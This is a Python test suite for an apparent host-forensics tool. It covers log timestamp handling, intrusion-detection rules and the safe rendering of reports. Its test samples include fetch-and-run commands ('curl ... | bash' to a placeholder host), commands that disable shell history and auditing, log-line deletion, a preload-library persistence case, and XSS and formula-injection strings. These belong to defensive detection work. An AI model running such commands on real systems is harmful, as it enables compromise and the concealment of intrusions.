import json
import struct
import sys
import unittest
from datetime import datetime, timezone
from pathlib import Path

sys.path[:0] = [str(Path(__file__).parent), str(Path(__file__).parent.parent)]
from helpers import archive, meta  # noqa: E402

from hosttrace import logs, timeline  # noqa: E402
from hosttrace.analyse import analyse  # noqa: E402
from hosttrace.archive import ArchiveError, Snapshot, _addr  # noqa: E402
from hosttrace.cli import match_expected, to_json  # noqa: E402
from hosttrace.context import signs  # noqa: E402
from hosttrace.logs import SyslogClock, local_to_utc, zone_of  # noqa: E402
from hosttrace.report import render  # noqa: E402


def utc(*a):
    return datetime(*a, tzinfo=timezone.utc).timestamp()


CLEAN = "2026-03-01T10:00:00Z"
LOGIN = "2026-03-01T{t}+00:00 test01 sshd[{pid}]: Accepted {how} for {user} from {ip} port 5000 ssh2"


class Clocks(unittest.TestCase):
    def setUp(self):
        self.berlin = zone_of({"timezone": "Europe/Berlin"})

    def test_offset_in_the_log_is_used(self):
        self.assertEqual(SyslogClock(self.berlin, utc(2026, 3, 1)).split("2026-02-01T12:00:00+05:30 host x: y")[0], utc(2026, 2, 1, 6, 30))

    def test_old_style_time_uses_the_server_zone_and_says_so(self):
        ts, _, assumed = SyslogClock(self.berlin, utc(2026, 8, 1)).split("Jul  4 12:00:00 host x: y")
        self.assertEqual((ts, assumed), (utc(2026, 7, 4, 10), True))

    def test_december_entry_read_in_january_belongs_to_last_year(self):
        self.assertEqual(SyslogClock(self.berlin, utc(2026, 1, 2)).split("Dec 31 23:30:00 host x: y")[0], utc(2025, 12, 31, 22, 30))

    def test_repeated_hour_in_autumn_follows_log_order(self):
        clock = SyslogClock(self.berlin, utc(2026, 11, 1))
        first = clock.split("Oct 25 02:50:00 host x: y")[0]
        second = clock.split("Oct 25 02:10:00 host x: y")[0]
        self.assertEqual((first, second), (utc(2026, 10, 25, 0, 50), utc(2026, 10, 25, 1, 10)))

    def test_unknown_zone_name_falls_back_to_the_offset(self):
        z = zone_of({"timezone": "unknown", "utc_offset": "-0330"})
        self.assertEqual(local_to_utc(datetime(2026, 1, 1, 0, 0), z), utc(2026, 1, 1, 3, 30))


class Parsing(unittest.TestCase):
    def test_repeated_message_counts_every_failure(self):
        e = logs.interpret(0, "sshd", "1", "message repeated 5 times: [ Failed password for root from 203.0.113.9 port 1 ssh2 ]", "f", "", False)
        self.assertEqual((e.kind, e.ip, e.data["count"]), ("login_failed", "203.0.113.9", 5))

    def test_username_cannot_forge_an_address(self):
        e = logs.interpret(0, "sshd", "1", "Failed password for invalid user x from 1.1.1.1 port 1 from 203.0.113.9 port 22 ssh2", "f", "", False)
        self.assertEqual(e.kind, "login_failed")
        self.assertEqual(e.ip, "203.0.113.9")

    def test_kernel_socket_addresses(self):
        self.assertEqual(_addr("0100007F:0016"), ("127.0.0.1", 22))
        self.assertEqual(_addr("B80D0120000000000000000001000000:01BB"), ("2001:db8::1", 443))

    def test_blank_login_records_are_counted(self):
        rec = struct.pack("<h2xi32s4s32s256shhiii4I20x", 7, 10, b"pts/0", b"", b"ana", b"203.0.113.9", 0, 0, 0, 1000, 0, int.from_bytes(bytes([203, 0, 113, 9]), "little"), 0, 0, 0)
        r = analyse(archive({"data/login/wtmp": rec + bytes(384)}), None)
        self.assertEqual((r.ctx.records[0].ip, r.ctx.blank_records), ("203.0.113.9", 1))
        self.assertTrue(any(f.rule == "HIDE-01" and f.severity == "critical" for f in r.findings))


class Signs(unittest.TestCase):
    def test_suspicious(self):
        for c in ("curl -fsS http://x.invalid/a | bash", "bash -c \"$(curl http://x.invalid)\"", "unset HISTFILE", "ln -sf /dev/null ~/.bash_history", "echo /x.so > /etc/ld.so.preload", "systemctl stop auditd", "sed -i '/x/d' /var/log/auth.log"):
            self.assertGreaterEqual(signs(c)[0], 3, c)

    def test_ordinary(self):
        for c in ("curl -O https://example.com/file.tar.gz", "sudo pkill -HUP rsyslogd", "tail -f /var/log/auth.log", "systemctl restart apache2", "chmod 755 /usr/local/bin/x", "ls -la ~/.ssh ~/.config", "git clone https://example.com/a.git", "less /var/log/syslog"):
            self.assertEqual(signs(c)[0], 0, c)


class Silence(unittest.TestCase):
    def run_with(self, minutes):
        lines = "".join(f"2026-03-01T{m // 60:02d}:{m % 60:02d}:00+00:00 test01 CRON[{m}]: (root) CMD (check)\n" for m in minutes)
        r = analyse(archive({"data/rootfs/var/log/syslog": lines}, at="2026-03-01T04:00:00Z"), None)
        return [e for e in r.events if e.kind == "gap"]

    def test_hole_in_a_steady_log_is_marked(self):
        gaps = self.run_with([m for m in range(0, 240) if not 90 <= m < 120])
        self.assertEqual([(e.data["seconds"]) for e in gaps], [31 * 60.0])

    def test_steady_log_has_no_gap(self):
        self.assertEqual(self.run_with(range(0, 240)), [])

    def test_log_that_stops_early_is_marked(self):
        self.assertEqual(len(self.run_with(range(0, 120))), 1)


class Archives(unittest.TestCase):
    def test_changed_evidence_is_noticed(self):
        p = archive({})
        import tarfile, io, gzip  # noqa: E401
        raw = gzip.decompress(p.read_bytes()).replace(b"/home/ana:/bin/bash", b"/home/ana:/bin/dash")
        p.write_bytes(gzip.compress(raw))
        self.assertEqual(Snapshot(p).problems, ["changed after collection: data/users/passwd"])
        self.assertTrue(any("Integrity" in w for w in analyse(p, None).warnings))

    def test_swapped_archives_are_refused(self):
        with self.assertRaises(ArchiveError):
            analyse(archive({}, at=CLEAN), archive({}))

    def test_rubbish_is_refused(self):
        p = archive({})
        p.write_bytes(b"not an archive")
        with self.assertRaises(ArchiveError):
            Snapshot(p)


class Rules(unittest.TestCase):
    def result(self, now, before=None):
        return analyse(archive(now), archive(before or {}, at=CLEAN))

    def rules(self, r, rule):
        return [f for f in r.findings if f.rule == rule]

    # The dynamic linker rule has no lab scenario. These made-up archives are its only test.
    def test_preload_file_with_unpackaged_library(self):
        t = utc(2026, 3, 1, 11)
        r = self.result({"data/rootfs/etc/ld.so.preload": "/usr/local/lib/libx.so\n", "data/packages/owned": "libc6\t/usr/lib/libc.so.6\n",
                         "data/files/watched.meta": meta("/etc/ld.so.preload", mtime=t, ctime=t) + meta("/usr/local/lib/libx.so", mode="755", mtime=t, ctime=t),
                         "data/proc/mapped_libraries": "12\t/usr/local/lib/libx.so\n"})
        f = self.rules(r, "PERSIST-04")[0]
        self.assertEqual((f.severity, f.confidence, f.techniques, f.ts), ("critical", "high", ["T1574.006"], t))
        self.assertTrue(any("12" in e.text for e in f.evidence))

    def test_preload_file_from_a_package_is_weaker(self):
        r = self.result({"data/rootfs/etc/ld.so.preload": "/usr/lib/libjemalloc.so.2\n", "data/packages/owned": "libjemalloc2\t/usr/lib/libjemalloc.so.2\n"})
        self.assertEqual(self.rules(r, "PERSIST-04")[0].severity, "medium")

    def test_preload_file_already_in_the_clean_snapshot_is_quiet(self):
        same = {"data/rootfs/etc/ld.so.preload": "/opt/agent/lib.so\n"}
        self.assertEqual(self.rules(self.result(same, same), "PERSIST-04"), [])

    def test_loader_variable_in_a_process(self):
        r = self.result({"data/proc/processes": "50\t1\t0\t1772362800\tnginx\t/usr/sbin/nginx\t/\tnginx\tLD_PRELOAD=/opt/y.so \t\n"})
        self.assertEqual(self.rules(r, "PERSIST-04")[0].severity, "high")

    def test_hidden_process(self):
        self.assertEqual(self.rules(self.result({"data/proc/hidden": "666\t/tmp/x\n# probed process numbers 1-900\n"}), "RUN-02")[0].severity, "critical")
        self.assertEqual(self.rules(self.result({"data/proc/hidden": "# probed process numbers 1-900\n"}), "RUN-02"), [])

    def test_second_root_account(self):
        r = self.result({"data/users/passwd": "root:x:0:0:root:/root:/bin/bash\nana:x:1000:1000::/home/ana:/bin/bash\ntoor:x:0:0::/root:/bin/bash\n"})
        self.assertEqual(self.rules(r, "ACCOUNT-02")[0].severity, "critical")

    def test_deleted_log_lines(self):
        line = LOGIN.format(t="09:00:00", pid=1, how="password", user="ana", ip="203.0.113.9")
        r = self.result({"data/rootfs/var/log/auth.log": "x\n"}, {"data/rootfs/var/log/auth.log": line + "\n"})
        self.assertTrue(any("disappeared" in f.title for f in self.rules(r, "HIDE-01")))

    def test_rotation_is_not_tampering(self):
        line = LOGIN.format(t="09:00:00", pid=1, how="password", user="ana", ip="203.0.113.9")
        r = self.result({"data/rootfs/var/log/auth.log": "", "data/rootfs/var/log/auth.log.1": line + "\n"}, {"data/rootfs/var/log/auth.log": line + "\n"})
        self.assertEqual(self.rules(r, "HIDE-01"), [])

    def test_recent_changes_alone_never_mean_compromise_without_a_clean_snapshot(self):
        t = utc(2026, 3, 1, 11)
        files = {f"data/rootfs/etc/cron.d/j{i}": "* * * * * root curl http://x.invalid | sh\n" for i in range(5)}
        files["data/files/watched.meta"] = "".join(meta(f"/etc/cron.d/j{i}", mtime=t, ctime=t) for i in range(5))
        r = analyse(archive(files), None)
        self.assertEqual((r.verdict, len(self.rules(r, "PERSIST-01"))), ("review", 5))

    def test_known_addresses_are_not_on_the_block_list(self):
        from hosttrace.analyse import actions
        from hosttrace.model import Finding
        f = [Finding("X", "t", [], "high", "high", [], [], "", "", actor=ip) for ip in ("203.0.113.9", "192.0.2.1")]
        contain = dict(actions(f, {"192.0.2.1"}))["Contain"]
        self.assertTrue(any(x.startswith("Block") and "203.0.113.9" in x and "192.0.2.1" not in x for x in contain))
        self.assertTrue(any(x.startswith("Do not block") and "192.0.2.1" in x for x in contain))

    def test_change_is_credited_to_the_session_that_contains_it(self):
        old = LOGIN.format(t="09:00:00", pid=1, how="publickey", user="ana", ip="192.0.2.1") + "\n"
        end = "2026-03-01T{t}+00:00 test01 sshd[{pid}]: pam_unix(sshd:session): session closed for user {user}\n"
        now = (old + LOGIN.format(t="11:00:00", pid=2, how="password", user="ana", ip="203.0.113.1") + "\n" + end.format(t="11:00:05", pid=2, user="ana")
               + LOGIN.format(t="11:00:06", pid=3, how="publickey", user="root", ip="203.0.113.2") + "\n" + end.format(t="11:00:20", pid=3, user="root"))
        t = utc(2026, 3, 1, 11, 0, 7)
        r = self.result({"data/rootfs/var/log/auth.log": now, "data/rootfs/etc/cron.d/x": "* * * * * root /bin/x\n", "data/files/watched.meta": meta("/etc/cron.d/x", mtime=t, ctime=t)},
                        {"data/rootfs/var/log/auth.log": old})
        self.assertEqual({f.actor: f.severity for f in self.rules(r, "ACCESS-03")}, {"203.0.113.1": "low", "203.0.113.2": "high"})

    def test_admin_explanation_needs_the_exact_name_and_a_known_address(self):
        old = LOGIN.format(t="09:00:00", pid=1, how="publickey", user="ana", ip="192.0.2.1") + "\n"
        t = utc(2026, 3, 1, 11, 0, 5)
        def case(ip, command):
            now = old + LOGIN.format(t="11:00:00", pid=2, how="publickey", user="ana", ip=ip) + "\n" + f"2026-03-01T11:00:04+00:00 test01 sudo:      ana : TTY=pts/0 ; PWD=/home/ana ; USER=root ; COMMAND={command}\n"
            r = self.result({"data/rootfs/var/log/auth.log": now, "data/rootfs/etc/sudoers.d/bob": "bob ALL=(root) /bin/ls\n", "data/files/watched.meta": meta("/etc/sudoers.d/bob", mtime=t, ctime=t)},
                            {"data/rootfs/var/log/auth.log": old})
            return self.rules(r, "ACCOUNT-03")[0].severity
        self.assertEqual(case("192.0.2.1", "/usr/bin/tee /etc/sudoers.d/bob"), "low")
        self.assertEqual(case("192.0.2.1", "/usr/sbin/useradd bob"), "medium")
        self.assertEqual(case("203.0.113.9", "/usr/bin/tee /etc/sudoers.d/bob"), "high")


class Output(unittest.TestCase):
    EVIL = "<script>alert(1)</script>"

    def test_evidence_cannot_inject_html_or_formulas(self):
        cmd = f"#1772362800\necho {self.EVIL} > /tmp/x && unset HISTFILE\n#1772362801\n=HYPERLINK(1); unset HISTFILE\n"
        r = analyse(archive({"data/rootfs/home/ana/.bash_history": cmd}), archive({}, at=CLEAN))
        page = render(r, self.EVIL)
        self.assertNotIn(self.EVIL, page)
        self.assertIn("&lt;script&gt;", page)
        self.assertEqual(page.count("<script>"), 1)
        out = Path(archive({})).parent / "t.csv"
        timeline.write_csv(out, r.ctx, r.events)
        self.assertIn("'=HYPERLINK", out.read_text())

    def test_page_loads_nothing(self):
        page = render(analyse(archive({}), archive({}, at=CLEAN)))
        self.assertIn("default-src 'none'", page)
        self.assertNotRegex(page, r"(src|href)=\"(https?:)?//|url\((?!data:)|@import")

    def test_terminal_codes_are_removed(self):
        r = analyse(archive({"data/rootfs/home/ana/.bash_history": "#1772362800\n\x1b[2Junset HISTFILE\n"}), archive({}, at=CLEAN))
        self.assertNotIn("\x1b", json.dumps(to_json(r), ensure_ascii=False))

    def test_expected_matching_needs_an_alert(self):
        f = {"alert": False, "techniques": ["T1053.003"], "title": "x /etc/cron.d/a", "evidence": []}
        want = [{"id": "a", "what": "w", "techniques": ["T1053"], "contains": ["/etc/cron.d/a"]}]
        self.assertIsNone(match_expected([f], want, {})[0][1])
        self.assertIsNotNone(match_expected([{**f, "alert": True}], want, {})[0][1])

    def test_nothing_found_is_not_called_clean(self):
        r = analyse(archive({}), archive({}, at=CLEAN))
        self.assertEqual(r.verdict, "none")
        self.assertIn("does not prove", r.headline)


if __name__ == "__main__":
    unittest.main()
